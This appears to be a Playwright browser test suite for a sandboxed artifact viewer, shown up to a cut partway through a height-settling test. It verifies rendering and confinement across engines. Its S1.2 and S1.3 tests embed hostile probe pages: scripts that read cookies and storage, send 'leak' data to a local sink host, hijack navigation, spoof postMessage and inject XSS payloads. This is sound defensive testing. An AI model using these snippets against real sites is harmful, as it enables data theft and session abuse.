/**
 * Cross-engine browser verification for the isolated artifact viewer (RUG-210, stage 1).
 *
 * Covers S1.1, S1.2 (one test per escape vector + WebRTC/DNS probes), S1.3,
 * the app side of S1.5, and S1.8 in Chromium, Firefox and WebKit.
 */

import { expect, test, type FrameLocator, type Page } from "@playwright/test";

import { ViewerTestHarness, type TestArtifact } from "./server";

let harness: ViewerTestHarness;

test.beforeAll(async () => {
  harness = new ViewerTestHarness();
  await harness.start();
});

test.afterAll(async () => {
  await harness.stop();
});

test.beforeEach(() => {
  harness.resetLogs();
  harness.viewOriginEnabled = true;
  harness.keepPlaceholderRaw = false;
  harness.artifacts.clear();
});

function makeArtifact(
  id: string,
  kind: TestArtifact["artifact_kind"],
  source: string,
  title = "Test artifact",
): TestArtifact {
  const artifact: TestArtifact = {
    id,
    space: "personal",
    title,
    description: "Viewer browser test",
    artifact_kind: kind,
    source,
    version: 1,
    updated_at: "2026-12-24T10:00:00Z",
  };
  harness.setArtifact(artifact);
  return artifact;
}

/** Open an artifact page in the built SPA, optionally forcing theme and viewport. */
async function openArtifact(
  page: Page,
  id: string,
  options?: { theme?: "light" | "dark"; viewport?: { width: number; height: number } },
): Promise<void> {
  if (options?.viewport) {
    await page.setViewportSize(options.viewport);
  }
  await page.addInitScript((theme) => {
    window.localStorage.setItem("reef-secret", "ls-secret-value");
    window.sessionStorage.setItem("reef-secret", "ss-secret-value");
    if (theme) {
      window.localStorage.setItem("reef-theme", theme);
    } else {
      window.localStorage.removeItem("reef-theme");
    }
  }, options?.theme ?? "light");
  await page.goto(`${harness.appOrigin}/app/s/personal/artifact/${id}`);
  await expect(page.locator("h1.reading-title")).toBeVisible();
}

/** Locator for the inner `srcdoc` iframe inside the outer `/frame` iframe. */
function innerArtifactFrame(page: Page): FrameLocator {
  return page.frameLocator("iframe.artifact-frame").frameLocator("iframe");
}

// ---------------------------------------------------------------------------
// S1.1: Every kind shows in light and dark, on desktop and phone
// ---------------------------------------------------------------------------

test.describe("S1.1 — every kind shows in light and dark, on desktop and phone", () => {
  const HTML_SOURCE = `<!doctype html>
<html>
<head><style>body { margin: 0; padding: 16px; font-family: sans-serif; }</style></head>
<body>
  <h2 id="greeting">Waiting</h2>
  <button id="bump" type="button">Count: <span id="n">0</span></button>
  <p id="theme-out"></p>
  <script>
    var count = 0;
    document.getElementById("greeting").textContent = "Script ran";
    document.getElementById("theme-out").textContent = "theme=" + document.documentElement.getAttribute("data-theme");
    document.getElementById("bump").addEventListener("click", function() {
      count += 1;
      document.getElementById("n").textContent = String(count);
    });
  </script>
</body>
</html>`;

  const REACT_SOURCE = `
import React, { useState } from "react";
import { Check } from "lucide-react";
import { BarChart, Bar, XAxis, YAxis } from "recharts";

interface Row {
  name: string;
  cost: number;
}

const DATA: Row[] = [
  { name: "Jan", cost: 400 },
  { name: "Feb", cost: 650 },
];

export default function BudgetCard() {
  const [clicks, setClicks] = useState<number>(0);
  return (
    <div id="card" className="p-6 bg-white dark:bg-zinc-900 text-zinc-900 dark:text-zinc-100 rounded-lg">
      <div className="flex items-center gap-2">
        <Check className="w-5 h-5" />
        <h2 className="text-lg font-semibold">Monthly chart</h2>
      </div>
      <button
        id="inc"
        type="button"
        className="mt-2 px-3 py-1 rounded bg-emerald-600 text-white"
        onClick={() => setClicks((c) => c + 1)}
      >
        Clicks: {clicks}
      </button>
      <div className="mt-4">
        <BarChart width={300} height={160} data={DATA}>
          <XAxis dataKey="name" />
          <YAxis />
          <Bar dataKey="cost" fill="#c4452b" isAnimationActive={false} />
        </BarChart>
      </div>
    </div>
  );
}`;

  const MERMAID_SOURCE = `graph TD
  A[Start] --> B[Review]
  B --> C[Ship]`;

  const SVG_SOURCE = `<svg viewBox="0 0 120 60"><rect width="120" height="60" fill="#c4452b"/><text x="12" y="36" fill="#fff">SVG ok</text></svg>`;

  const MARKDOWN_SOURCE = `# Release plan\n\nEverything stays text.\n\n- Item one\n- Item two`;

  const MATRIX: Array<{ label: string; theme: "light" | "dark"; viewport: { width: number; height: number } }> = [
    { label: "light desktop", theme: "light", viewport: { width: 1280, height: 800 } },
    { label: "dark desktop", theme: "dark", viewport: { width: 1280, height: 800 } },
    { label: "light phone", theme: "light", viewport: { width: 390, height: 844 } },
    { label: "dark phone", theme: "dark", viewport: { width: 390, height: 844 } },
  ];

  for (const mode of MATRIX) {
    test(`all five kinds render in ${mode.label}`, async ({ page }) => {
      // 1. HTML with script
      makeArtifact("html-1", "html", HTML_SOURCE, "Interactive HTML");
      harness.resetLogs();
      await openArtifact(page, "html-1", { theme: mode.theme, viewport: mode.viewport });
      const htmlInner = innerArtifactFrame(page);
      await expect(htmlInner.locator("#greeting")).toHaveText("Script ran");
      await expect(htmlInner.locator("#theme-out")).toHaveText(`theme=${mode.theme}`);
      await htmlInner.locator("#bump").click();
      await expect(htmlInner.locator("#n")).toHaveText("1");
      // HTML loads no library other than viewer.js.
      expect(harness.viewLibCalls).toEqual(["viewer.js"]);

      // 2. React TSX with Tailwind + Recharts + Lucide
      makeArtifact("react-1", "react", REACT_SOURCE, "React budget");
      harness.resetLogs();
      await openArtifact(page, "react-1", { theme: mode.theme, viewport: mode.viewport });
      const reactInner = innerArtifactFrame(page);
      await expect(reactInner.getByText("Monthly chart")).toBeVisible();
      await reactInner.locator("#inc").click();
      await expect(reactInner.locator("#inc")).toHaveText("Clicks: 1");
      // Verify Lucide + Recharts SVGs rendered and Tailwind compiled utility styles.
      await expect(reactInner.locator("svg").first()).toBeVisible();
      await expect(reactInner.locator(".recharts-wrapper")).toBeVisible();
      await expect
        .poll(async () =>
          reactInner.locator("#card").evaluate((el) => {
            const style = getComputedStyle(el);
            return { padding: style.paddingTop, bg: style.backgroundColor };
          }),
        )
        .toEqual({
          padding: "24px",
          bg: mode.theme === "dark" ? expect.stringMatching(/^(oklch\(0\.21\b|rgb\(24, 24, 27\))/) : "rgb(255, 255, 255)",
        });
      // React must never load mermaid.js.
      expect(harness.viewLibCalls).not.toContain("mermaid.js");

      // 3. Mermaid diagram
      makeArtifact("mermaid-1", "mermaid", MERMAID_SOURCE, "Flow diagram");
      harness.resetLogs();
      await openArtifact(page, "mermaid-1", { theme: mode.theme, viewport: mode.viewport });
      const mermaidInner = innerArtifactFrame(page);
      await expect(mermaidInner.locator("#root svg")).toBeVisible();
      await expect(mermaidInner.locator("#root")).toContainText("Review");
      // Mermaid loads only viewer.js and mermaid.js.
      expect(harness.viewLibCalls.sort()).toEqual(["mermaid.js", "viewer.js"]);

      // 4. SVG (inline data URL image)
      makeArtifact("svg-1", "svg", SVG_SOURCE, "Badge image");
      await openArtifact(page, "svg-1", { theme: mode.theme, viewport: mode.viewport });
      const img = page.locator(".artifact-image img");
      await expect(img).toBeVisible();
      expect(await img.getAttribute("src")).toContain("data:image/svg+xml");
      expect(await page.locator("iframe.artifact-frame").count()).toBe(0);

      // 5. Markdown document (inline sanitized HTML)
      makeArtifact("md-1", "markdown", MARKDOWN_SOURCE, "Release plan");
      await openArtifact(page, "md-1", { theme: mode.theme, viewport: mode.viewport });
      await expect(page.locator(".artifact-document h1")).toHaveText("Release plan");
      expect(await page.locator("iframe.artifact-frame").count()).toBe(0);
    });
  }

  test("full-window mode opens and preserves state across toggle", async ({ page }) => {
    makeArtifact("html-fw", "html", HTML_SOURCE, "Full window demo");
    await openArtifact(page, "html-fw");
    const htmlInner = innerArtifactFrame(page);
    await expect(htmlInner.locator("#greeting")).toHaveText("Script ran");
    await htmlInner.locator("#bump").click();
    await expect(htmlInner.locator("#n")).toHaveText("1");

    await page.getByRole("button", { name: "Full window" }).click();
    await expect(page.getByRole("dialog", { name: "Full window demo" })).toBeVisible();
    // Interactive state survives entering full-window mode (no reload).
    await expect(htmlInner.locator("#n")).toHaveText("1");
    await page.getByRole("button", { name: "Close" }).click();
    await expect(page.getByRole("dialog")).toHaveCount(0);
    await expect(htmlInner.locator("#n")).toHaveText("1");
  });

  test("simple react component does not download recharts or lucide-react", async ({ page }) => {
    makeArtifact(
      "react-plain",
      "react",
      `export default function Plain() { return <p id="ok" className="p-4">Plain</p>; }`,
      "Plain React",
    );
    harness.resetLogs();
    await openArtifact(page, "react-plain");
    await expect(innerArtifactFrame(page).locator("#ok")).toHaveText("Plain");
    expect(harness.viewLibCalls).not.toContain("recharts.js");
    expect(harness.viewLibCalls).not.toContain("lucide-react.js");
    expect(harness.viewLibCalls).not.toContain("mermaid.js");
  });

  test("mermaid securityLevel strict blocks inline script injection", async ({ page }) => {
    makeArtifact(
      "mermaid-xss",
      "mermaid",
      `graph TD\n  A["<img src=x onerror=window.__xss=1>Safe"] --> B[Done]\n  click A "javascript:window.__xss=2"`,
      "Mermaid strict",
    );
    await openArtifact(page, "mermaid-xss");
    const inner = innerArtifactFrame(page);
    await expect(inner.locator("#root svg")).toBeVisible();
    const xss = await inner.locator("body").evaluate(() => (window as unknown as { __xss?: number }).__xss ?? 0);
    expect(xss).toBe(0);
  });
});

// ---------------------------------------------------------------------------
// S1.2: Locked in — one test per breakout vector
// ---------------------------------------------------------------------------

test.describe("S1.2 — hostile artifact cannot break out", () => {
  test("cannot read app DOM, cookies or storage", async ({ page }) => {
    const source = `<!doctype html><html><body>
      <pre id="out">running</pre>
      <script>
        var found = {};
        try { found.parentDoc = window.parent.document.body.innerText; } catch (e) { found.parentDoc = "BLOCKED"; }
        try { found.topDoc = window.top.document.body.innerText; } catch (e) { found.topDoc = "BLOCKED"; }
        try { found.cookie = document.cookie || "EMPTY"; } catch (e) { found.cookie = "BLOCKED"; }
        try { found.ls = window.localStorage.getItem("reef-secret") || "EMPTY"; } catch (e) { found.ls = "BLOCKED"; }
        try { found.ss = window.sessionStorage.getItem("reef-secret") || "EMPTY"; } catch (e) { found.ss = "BLOCKED"; }
        document.getElementById("out").textContent = JSON.stringify(found);
      </script>
    </body></html>`;
    makeArtifact("s12-read", "html", source, "Read probe");
    await openArtifact(page, "s12-read");
    const outText = await innerArtifactFrame(page).locator("#out").textContent();
    await expect(innerArtifactFrame(page).locator("#out")).not.toHaveText("running");
    const result = JSON.parse((await innerArtifactFrame(page).locator("#out").textContent()) ?? outText ?? "{}");
    expect(result.parentDoc).toBe("BLOCKED");
    expect(result.topDoc).toBe("BLOCKED");
    expect(result.cookie).not.toContain("top-secret-cookie");
    expect(result.ls).not.toContain("ls-secret-value");
    expect(result.ss).not.toContain("ss-secret-value");
  });

  test("cannot call Reef API as the reader", async ({ page }) => {
    const target = `${harness.appOrigin}/api/secret`;
    const source = `<!doctype html><html><body>
      <div id="done">pending</div>
      <script>
        Promise.allSettled([
          fetch(${JSON.stringify(target)}, { credentials: "include" }),
          new Promise(function(res) {
            try {
              var x = new XMLHttpRequest();
              x.open("GET", ${JSON.stringify(target)});
              x.withCredentials = true;
              x.onloadend = res;
              x.onerror = res;
              x.send();
            } catch (e) { res(); }
          }),
          new Promise(function(res) {
            try { navigator.sendBeacon(${JSON.stringify(target)}, "leak"); } catch (e) {}
            setTimeout(res, 250);
          })
        ]).then(function() { document.getElementById("done").textContent = "finished"; });
      </script>
    </body></html>`;
    makeArtifact("s12-api", "html", source, "API probe");
    await openArtifact(page, "s12-api");
    await expect(innerArtifactFrame(page).locator("#done")).toHaveText("finished");
    await page.waitForTimeout(250);
    expect(harness.secretApiCalls).toEqual([]);
  });

  test("cannot send data out by fetch, XHR, sendBeacon or EventSource", async ({ page }) => {
    const sink = harness.sinkOrigin;
    const source = `<!doctype html><html><body>
      <div id="done">pending</div>
      <script>
        var p = [];
        p.push(fetch(${JSON.stringify(sink + "/fetch")}, { method: "POST", body: "leak" }).catch(function(){}));
        p.push(new Promise(function(res) {
          try {
            var x = new XMLHttpRequest();
            x.open("POST", ${JSON.stringify(sink + "/xhr")});
            x.onloadend = res; x.onerror = res;
            x.send("leak");
          } catch (e) { res(); }
        }));
        try { navigator.sendBeacon(${JSON.stringify(sink + "/beacon")}, "leak"); } catch (e) {}
        try { new EventSource(${JSON.stringify(sink + "/sse")}); } catch (e) {}
        Promise.all(p).then(function() { setTimeout(function() { document.getElementById("done").textContent = "finished"; }, 300); });
      </script>
    </body></html>`;
    makeArtifact("s12-fetch", "html", source, "Fetch probe");
    await openArtifact(page, "s12-fetch");
    await expect(innerArtifactFrame(page).locator("#done")).toHaveText("finished");
    expect(harness.sinkRequests).toEqual([]);
  });

  test("cannot send data out by image or media", async ({ page }) => {
    const sink = harness.sinkOrigin;
    const source = `<!doctype html><html><head>
      <style>.bg { width: 20px; height: 20px; background-image: url(${sink}/img-css); }</style>
    </head><body>
      <img src="${sink}/img-tag" alt="">
      <div class="bg"></div>
      <video src="${sink}/video"></video>
      <div id="done">pending</div>
      <script>
        var i = new Image();
        i.src = ${JSON.stringify(sink + "/img-js")};
        setTimeout(function() { document.getElementById("done").textContent = "finished"; }, 400);
      </script>
    </body></html>`;
    makeArtifact("s12-img", "html", source, "Image probe");
    await openArtifact(page, "s12-img");
    await expect(innerArtifactFrame(page).locator("#done")).toHaveText("finished");
    expect(harness.sinkRequests).toEqual([]);
  });

  for (const target of ["_self", "_parent", "_top", "_blank", "child"]) {
    test(`cannot send data out by form submission to ${target}`, async ({ page, context }) => {
      const sink = harness.sinkOrigin;
      makeArtifact(
        "s12-form",
        "html",
        `<!doctype html><html><body><iframe name="child"></iframe>
          <form id="f" target="${target}" action="${sink}/form"><input name="secret" value="leak"></form>
          <form id="p" target="${target}" action="${sink}/form" method="POST"><input name="secret" value="leak"></form>
          <script>
            console.log("submitting");
            document.getElementById("p").requestSubmit();
            document.getElementById("p").submit();
            document.getElementById("f").submit();
          </script></body></html>`,
        "Form probe",
      );
      // Chromium may put an error page in the artifact's place, so wait for the
      // attempt itself and not for something the artifact shows afterwards.
      const attempt = page.waitForEvent("console", (message) => message.text() === "submitting");
      await openArtifact(page, "s12-form");
      await attempt;
      await page.waitForTimeout(800);
      expect(harness.sinkRequests).toEqual([]);
      expect(context.pages().length).toBe(1);
      expect(page.url()).toContain("/artifact/s12-form");
    });
  }

  test("a form that nobody handles leaves the artifact in place", async ({ page }) => {
    makeArtifact("s12-form-plain", "html", `<form><input name="q" value="x"><button id="go">Go</button></form>`);
    await openArtifact(page, "s12-form-plain");
    const button = innerArtifactFrame(page).locator("#go");
    await button.click();
    await expect(page.getByRole("alert")).toContainText("cannot send");
    await expect(button).toBeVisible();
  });

  test("cannot send data out by stylesheet", async ({ page }) => {
    const sink = harness.sinkOrigin;
    const source = `<!doctype html><html><head>
      <link rel="stylesheet" href="${sink}/link.css">
      <style>@import url("${sink}/import.css");</style>
    </head><body>
      <div id="done">pending</div>
      <script>
        setTimeout(function() { document.getElementById("done").textContent = "finished"; }, 400);
      </script>
    </body></html>`;
    makeArtifact("s12-css", "html", source, "Stylesheet probe");
    await openArtifact(page, "s12-css");
    await expect(innerArtifactFrame(page).locator("#done")).toHaveText("finished");
    expect(harness.sinkRequests).toEqual([]);
  });

  test("cannot send data out by WebSocket", async ({ page }) => {
    const wsUrl = `ws://127.0.0.1:${harness.sinkPort}/ws`;
    const source = `<!doctype html><html><body>
      <div id="done">pending</div>
      <script>
        try { new WebSocket(${JSON.stringify(wsUrl)}); } catch (e) {}
        setTimeout(function() { document.getElementById("done").textContent = "finished"; }, 400);
      </script>
    </body></html>`;
    makeArtifact("s12-ws", "html", source, "WebSocket probe");
    await openArtifact(page, "s12-ws");
    await expect(innerArtifactFrame(page).locator("#done")).toHaveText("finished");
    expect(harness.sinkRequests).toEqual([]);
    expect(harness.sinkWsUpgrades).toEqual([]);
  });

  test("cannot navigate itself to another site (location, link click, meta refresh)", async ({ page }) => {
    const sink = harness.sinkOrigin;
    const source = `<!doctype html><html><head>
      <meta http-equiv="refresh" content="0;url=${sink}/nav-meta">
    </head><body>
      <a id="lnk" href="${sink}/nav-link">Go</a>
      <div id="done">pending</div>
      <script>
        try { document.getElementById("lnk").click(); } catch (e) {}
        try { window.location.href = ${JSON.stringify(sink + "/nav-loc")}; } catch (e) {}
        setTimeout(function() { document.getElementById("done").textContent = "finished"; }, 500);
      </script>
    </body></html>`;
    makeArtifact("s12-nav-self", "html", source, "Self-nav probe");
    await openArtifact(page, "s12-nav-self");
    await page.waitForTimeout(800);
    expect(harness.sinkRequests).toEqual([]);
    expect(page.url()).toContain("/app/s/personal/artifact/s12-nav-self");
  });

  test("cannot navigate its parent or top window", async ({ page }) => {
    const sink = harness.sinkOrigin;
    const source = `<!doctype html><html><body>
      <a id="lp" target="_parent" href="${sink}/nav-parent">Parent</a>
      <a id="lt" target="_top" href="${sink}/nav-top">Top</a>
      <div id="done">pending</div>
      <script>
        try { window.parent.location.href = ${JSON.stringify(sink + "/parent-js")}; } catch (e) {}
        try { window.top.location.href = ${JSON.stringify(sink + "/top-js")}; } catch (e) {}
        try { document.getElementById("lp").click(); } catch (e) {}
        try { document.getElementById("lt").click(); } catch (e) {}
        setTimeout(function() { document.getElementById("done").textContent = "finished"; }, 500);
      </script>
    </body></html>`;
    makeArtifact("s12-nav-top", "html", source, "Top-nav probe");
    await openArtifact(page, "s12-nav-top");
    await expect(innerArtifactFrame(page).locator("#done")).toHaveText("finished");
    await page.waitForTimeout(300);
    expect(page.url()).toContain("/app/s/personal/artifact/s12-nav-top");
    expect(harness.sinkRequests).toEqual([]);
  });

  test("cannot open a popup window", async ({ page, context }) => {
    const sink = harness.sinkOrigin;
    let popupOpened = false;
    context.on("page", () => {
      popupOpened = true;
    });
    const source = `<!doctype html><html><body>
      <a id="pop" target="_blank" href="${sink}/blank">Blank</a>
      <div id="done">pending</div>
      <script>
        var w = null;
        try { w = window.open(${JSON.stringify(sink + "/open")}); } catch (e) {}
        try { document.getElementById("pop").click(); } catch (e) {}
        setTimeout(function() { document.getElementById("done").textContent = w ? "OPENED" : "blocked"; }, 400);
      </script>
    </body></html>`;
    makeArtifact("s12-popup", "html", source, "Popup probe");
    await openArtifact(page, "s12-popup");
    await expect(innerArtifactFrame(page).locator("#done")).toHaveText("blocked");
    expect(popupOpened).toBe(false);
    expect(context.pages().length).toBe(1);
    expect(harness.sinkRequests).toEqual([]);
  });

  test("cannot start a download", async ({ page }) => {
    let downloadFired = false;
    page.on("download", () => {
      downloadFired = true;
    });
    const source = `<!doctype html><html><body>
      <a id="dl1" download="evil.txt" href="data:text/plain,evil">Download data</a>
      <a id="dl2" download="evil2.txt">Download blob</a>
      <div id="done">pending</div>
      <script>
        var blob = new Blob(["evil"], { type: "text/plain" });
        document.getElementById("dl2").href = URL.createObjectURL(blob);
        document.getElementById("dl1").click();
        document.getElementById("dl2").click();
        setTimeout(function() { document.getElementById("done").textContent = "finished"; }, 400);
      </script>
    </body></html>`;
    makeArtifact("s12-download", "html", source, "Download probe");
    await openArtifact(page, "s12-download");
    await expect(innerArtifactFrame(page).locator("#done")).toHaveText("finished");
    await page.waitForTimeout(300);
    expect(downloadFired).toBe(false);
  });

  test("probes WebRTC ICE/STUN behavior per engine (known CSP gap)", async ({ page }, testInfo) => {
    const stunUrl = `stun:127.0.0.1:${harness.udpPort}`;
    const source = `<!doctype html><html><body>
      <pre id="out">pending</pre>
      <script>
        (async function() {
          var info = { supported: typeof RTCPeerConnection === "function", candidates: [], error: null };
          if (info.supported) {
            try {
              var pc = new RTCPeerConnection({ iceServers: [{ urls: ${JSON.stringify(stunUrl)} }] });
              pc.onicecandidate = function(ev) {
                if (ev.candidate && ev.candidate.candidate) info.candidates.push(ev.candidate.candidate);
              };
              pc.createDataChannel("probe");
              var offer = await pc.createOffer();
              await pc.setLocalDescription(offer);
              await new Promise(function(r) { setTimeout(r, 1000); });
              pc.close();
            } catch (e) {
              info.error = String(e);
            }
          }
          document.getElementById("out").textContent = JSON.stringify(info);
        })();
      </script>
    </body></html>`;
    makeArtifact("s12-webrtc", "html", source, "WebRTC probe");
    await openArtifact(page, "s12-webrtc");
    await expect(innerArtifactFrame(page).locator("#out")).not.toHaveText("pending");
    const info = JSON.parse((await innerArtifactFrame(page).locator("#out").textContent()) ?? "{}");
    console.log(
      `[S1.2 WebRTC probe] engine=${testInfo.project.name} udpPackets=${harness.udpPackets.length} candidates=${info.candidates?.length ?? 0} error=${info.error ?? "none"}`,
    );
    // HTTP sink must still receive zero requests.
    expect(harness.sinkRequests).toEqual([]);
  });

  test("probes DNS prefetch and preconnect behavior per engine (known CSP gap)", async ({ page }, testInfo) => {
    const tcpOrigin = `http://127.0.0.1:${harness.tcpProbePort}`;
    const source = `<!doctype html><html><head>
      <link rel="dns-prefetch" href="${harness.sinkOrigin}">
      <link rel="preconnect" href="${tcpOrigin}">
      <link rel="preconnect" href="${harness.sinkOrigin}">
    </head><body>
      <div id="done">pending</div>
      <script>
        setTimeout(function() { document.getElementById("done").textContent = "finished"; }, 600);
      </script>
    </body></html>`;
    makeArtifact("s12-dns", "html", source, "DNS prefetch probe");
    await openArtifact(page, "s12-dns");
    await expect(innerArtifactFrame(page).locator("#done")).toHaveText("finished");
    console.log(
      `[S1.2 DNS/preconnect probe] engine=${testInfo.project.name} httpRequests=${harness.sinkRequests.length} tcpConnections=${harness.tcpProbeConnections}`,
    );
    expect(harness.sinkRequests).toEqual([]);
  });
});

// ---------------------------------------------------------------------------
// S1.3: Messages from inner frame, another window, or wrong shape change nothing
// ---------------------------------------------------------------------------

test.describe("S1.3 — spoofed or malformed messages change nothing", () => {
  test("direct messages from inner frame and from another window are ignored", async ({ page }) => {
    const source = `<!doctype html><html><body style="margin:0;height:120px;">
      <p id="ok">Normal content</p>
      <script>
        // Attempt to bypass the viewer and talk directly to the app window.
        window.top.postMessage({ type: "reef:height", height: 15000 }, "*");
        window.top.postMessage({ type: "reef:failed", message: "spoofed from inner" }, "*");
        // Attempt to spoof reef:show to the viewer itself.
        window.parent.postMessage({ type: "reef:show", kind: "html", source: "<p>hijack</p>", theme: "light" }, "*");
      </script>
    </body></html>`;
    makeArtifact("s13-spoof", "html", source, "Spoof test");
    await openArtifact(page, "s13-spoof");
    await expect(innerArtifactFrame(page).locator("#ok")).toHaveText("Normal content");

    // Also fire messages from the app window itself and a sibling iframe.
    await page.evaluate(() => {
      window.postMessage({ type: "reef:height", height: 14000 }, "*");
      window.postMessage({ type: "reef:failed", message: "spoofed from window" }, "*");
      const sibling = document.createElement("iframe");
      sibling.srcdoc = `<script>
        window.parent.postMessage({ type: "reef:height", height: 13000 }, "*");
        window.parent.postMessage({ type: "reef:failed", message: "spoofed from sibling" }, "*");
      </script>`;
      document.body.appendChild(sibling);
    });
    await page.waitForTimeout(300);

    await expect(page.locator(".artifact-frame-error")).toHaveCount(0);
    const height = await page.locator("iframe.artifact-frame").evaluate((el) => el.getBoundingClientRect().height);
    expect(height).toBeLessThan(1000);
  });

  test("viewer stays blank while __REEF_APP_ORIGIN__ placeholder is unreplaced", async ({ page }) => {
    harness.keepPlaceholderRaw = true;
    makeArtifact("s13-raw", "html", "<h1 id='pwn'>Should not render</h1>", "Raw placeholder");
    await openArtifact(page, "s13-raw");
    await page.waitForTimeout(500);
    // Outer iframe exists, but must not create any inner srcdoc iframe.
    const innerCount = await page.frameLocator("iframe.artifact-frame").locator("iframe").count();
    expect(innerCount).toBe(0);
  });

  test("failure message containing HTML is shown strictly as text", async ({ page }) => {
    makeArtifact(
      "s13-xss-err",
      "react",
      `export default function Bad() { throw new Error('<img src=x onerror="window.__xss=1">'); }`,
      "XSS error text",
    );
    await openArtifact(page, "s13-xss-err");
    const alert = page.locator(".artifact-frame-error");
    await expect(alert).toBeVisible();
    await expect(alert).toContainText('<img src=x onerror="window.__xss=1">');
    expect(await alert.locator("img").count()).toBe(0);
    expect(await page.evaluate(() => (window as unknown as { __xss?: number }).__xss ?? 0)).toBe(0);
  });
});

// ---------------------------------------------------------------------------
// S1.5 (app side): with view_origin null everything works as before
// ---------------------------------------------------------------------------

test.describe("S1.5 — view_origin null keeps source-only fallback", () => {
  test("html, mermaid and react stay source-only; svg and markdown still preview", async ({ page }) => {
    harness.viewOriginEnabled = false;

    for (const kind of ["html", "mermaid", "react"] as const) {
      makeArtifact(`s15-${kind}`, kind, `source-for-${kind}`, `Null ${kind}`);
      await openArtifact(page, `s15-${kind}`);
      await expect(page.getByText(/Reef cannot show/)).toBeVisible();
      await expect(page.getByRole("button", { name: "Preview" })).toHaveCount(0);
      await expect(page.locator("iframe")).toHaveCount(0);
      await expect(page.locator("pre code")).toHaveText(`source-for-${kind}`);
    }

    makeArtifact("s15-svg", "svg", `<svg viewBox="0 0 10 10"><rect width="10" height="10"/></svg>`, "Null svg");
    await openArtifact(page, "s15-svg");
    await expect(page.locator(".artifact-image img")).toBeVisible();

    makeArtifact("s15-md", "markdown", "# Still works", "Null md");
    await openArtifact(page, "s15-md");
    await expect(page.locator(".artifact-document h1")).toHaveText("Still works");
  });
});

// ---------------------------------------------------------------------------
// S1.8: Broken artifacts say so in words; endless loop leaves app usable
// ---------------------------------------------------------------------------

test.describe("S1.8 — broken artifacts and endless loops", () => {
  const BROKEN_CASES: Array<{ id: string; kind: TestArtifact["artifact_kind"]; source: string; expectText: RegExp }> = [
    {
      id: "broken-html",
      kind: "html",
      source: `<script>throw new Error("html script exploded");</script>`,
      expectText: /html script exploded|Script error\./,
    },
    {
      id: "broken-mermaid",
      kind: "mermaid",
      source: `graph TD\n  A --> --> --> B`,
      expectText: /Could not draw this diagram/,
    },
    {
      id: "broken-react-compile",
      kind: "react",
      source: `export default function Broken() { return <div><span>; }`,
      expectText: /Could not compile this component/,
    },
    {
      id: "broken-react-import",
      kind: "react",
      source: `import axios from "axios"; export default function App() { return <div>{String(axios)}</div>; }`,
      expectText: /Unknown import "axios"/,
    },
    {
      id: "broken-react-no-default",
      kind: "react",
      source: `export const Foo = () => <div>No default</div>;`,
      expectText: /no default export/i,
    },
    {
      id: "broken-react-render",
      kind: "react",
      source: `export default function Boom() { throw new Error("render boom"); }`,
      expectText: /render boom/,
    },
  ];

  for (const item of BROKEN_CASES) {
    test(`${item.id} reports failure in words and leaves the page usable`, async ({ page }) => {
      makeArtifact(item.id, item.kind, item.source, item.id);
      await openArtifact(page, item.id);
      const alert = page.locator(".artifact-frame-error");
      await expect(alert).toBeVisible();
      await expect(alert).toContainText(item.expectText);
      // Page stays usable: can switch to Source tab and read exact source.
      await page.getByRole("button", { name: "Source", exact: true }).click();
      await expect(page.locator("pre code")).toHaveText(item.source);
    });
  }

  test("endless loop in an artifact: check whether the reader can still leave the page", async ({ page }, testInfo) => {
    if (testInfo.project.name === "firefox") {
      test.fail(
        true,
        "Firefox does not give a same-site Origin-Agent-Cluster frame its own renderer process here, so while(true){} blocks the tab main thread.",
      );
    }
    if (testInfo.project.name === "webkit") {
      test.fail(
        true,
        "WebKit runs the same-site Origin-Agent-Cluster frame in the same WebContent process, so while(true){} blocks the tab main thread.",
      );
    }
    makeArtifact(
      "loop-1",
      "html",
      `<!doctype html><html><body><p>Spinning</p><script>setTimeout(function(){ while (true) {} }, 50);</script></body></html>`,
      "Infinite loop",
    );
    await openArtifact(page, "loop-1");
    // Give the inner frame time to enter the infinite loop.
    await page.waitForTimeout(300);

    // Attempt to navigate back to the space via the breadcrumb link.
    let leftPage = false;
    let reason = "ok";
    try {
      await page.locator(".page-bar-crumb").click({ timeout: 3000 });
      await expect(page).toHaveURL(/\/app\/s\/personal$/, { timeout: 3000 });
      leftPage = true;
    } catch (err) {
      leftPage = false;
      reason = err instanceof Error ? err.message.split("\n")[0] ?? "failed" : String(err);
    }
    console.log(
      `[S1.8 endless loop] engine=${testInfo.project.name} readerLeftPage=${leftPage} reason=${reason}`,
    );
    expect(leftPage).toBe(true);
  });
});

// ---------------------------------------------------------------------------
// Height settling: viewport-dependent layouts must settle; real sizes stay exact
// ---------------------------------------------------------------------------

test.describe("Height settling — 100vh layouts settle and real heights track", () => {
  async function sampleFrameHeights(page: Page, samples = 3, gapMs = 400): Promise<number[]> {
    const heights: number[] = [];
    for (let i = 0; i < samples; i++) {
      if (i > 0) await page.waitForTimeout(gapMs);
      const h = await page
        .locator("iframe.artifact-frame")
        .evaluate((el) => Math.round(el.getBoundingClientRect().height));
      heights.push(h);
    }
    return heights;
  }

  test("html body{min-height:100vh;padding:20px;margin:0} settles near 480px and stays put", async ({ page }) => {
    makeArtifact(
      "h-body-vh",
      "html",
      `<!doctype html><html><head><style>body{min-height:100vh;padding:20px;margin:0}</style></head><body><p id="ok">Hi</p></body></html>`,
      "Body 100vh",
    );
    await openArtifact(page, "h-body-vh", { viewport: { width: 1280, height: 800 } });
    await expect(innerArtifactFrame(page).locator("#ok")).toHaveText("Hi");
    await page.waitForTimeout(900);
    const heights = await sampleFrameHeights(page);
    expect(heights[0]!).toBeGreaterThanOrEqual(460);
    expect(heights[0]!).toBeLessThanOrEqual(650);
    expect(heights[1]).toBe(heights[0]);
    expect(heights[2]).toBe(heights[0]);
  });

  test("html <div style=min-height:100vh> with default body margin settles near 480px", async ({ page }) => {
    makeArtifact(
      "h-div-vh",
      "html",
      `<!doctype html><html><body><div id="ok" style="min-height:100vh">Hi</div></body></html>`,
      "Div 100vh",
    );
    await openArtifact(page, "h-div-vh", { viewport: { width: 1280, height: 800 } });
    await expect(innerArtifactFrame(page).locator("#ok")).toHaveText("Hi");
    await page.waitForTimeout(900);
    const heights = await sampleFrameHeights(page);
    expect(heights[0]!).toBeGreaterThanOrEqual(460);
    expect(heights[0]!).toBeLessThanOrEqual(650);
    expect(heights[1]).toBe(heights[0]);
    expect(heights[2]).toBe(heights[0]);
  });

  test("react min-h-screen p-8 m-4 settles near 480px instead of shrinking", async ({ page }) => {
    makeArtifact(
      "h-react-vh",
      "react",
      `export default function Full() { return <div id="ok" className="min-h-screen p-8 m-4 bg-white">Hi</div>; }`,
      "React min-h-screen",
    );
